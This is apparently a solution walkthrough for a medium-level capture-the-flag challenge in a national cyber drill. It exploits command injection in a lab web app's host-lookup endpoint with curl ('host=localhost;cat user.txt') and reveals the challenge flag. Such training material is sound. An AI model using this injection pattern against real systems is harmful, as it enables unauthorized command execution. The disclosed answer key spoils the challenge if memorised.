# Solution — 10-vapt / medium

**Given to you:** `problem/10-vapt/medium/` → `problem.md`, `app.py`, `start-target.sh`

### Step 1 — Copy the provided files into the lab working area

**Command**
```bash
cd /home/azureuser/hackathon-national-cyber-drill-2026
mkdir -p lab/workspace/vapt-med
cp problem/10-vapt/medium/app.py problem/10-vapt/medium/start-target.sh lab/workspace/vapt-med/
```

### Step 2 — Start the lab and open TWO shells inside it

**Command (Shell A — boots the target, leave it running)**
```bash
./lab/lab.sh up
./lab/lab.sh shell
cd ~/workspace/vapt-med
bash start-target.sh
```

**Command (Shell B — the attack shell)**
```bash
./lab/lab.sh shell
```

### Step 3 — Confirm the lookup feature works (curl)

**Command**
```bash
curl -s "http://127.0.0.1:5000/lookup?host=localhost"
```

**Expected output**
```
<pre>localhost has address 127.0.0.1
</pre>
```

### Step 4 — Inject a second command and read the user flag (curl)

**Command**
```bash
curl -s "http://127.0.0.1:5000/lookup?host=localhost;cat%20user.txt"
```

**Expected output**
```
<pre>localhost has address 127.0.0.1
NCD2026{c0mm4nd_1nj3ct10n_f00th0ld}
</pre>
```
The `;` ends the `host` command and `cat user.txt` runs as a second command.
(`%20` is the URL-encoded space.)

### Step 5 — Stop the target

Back in Shell A, press `Ctrl-C`.

### Flag

```
NCD2026{c0mm4nd_1nj3ct10n_f00th0ld}
```
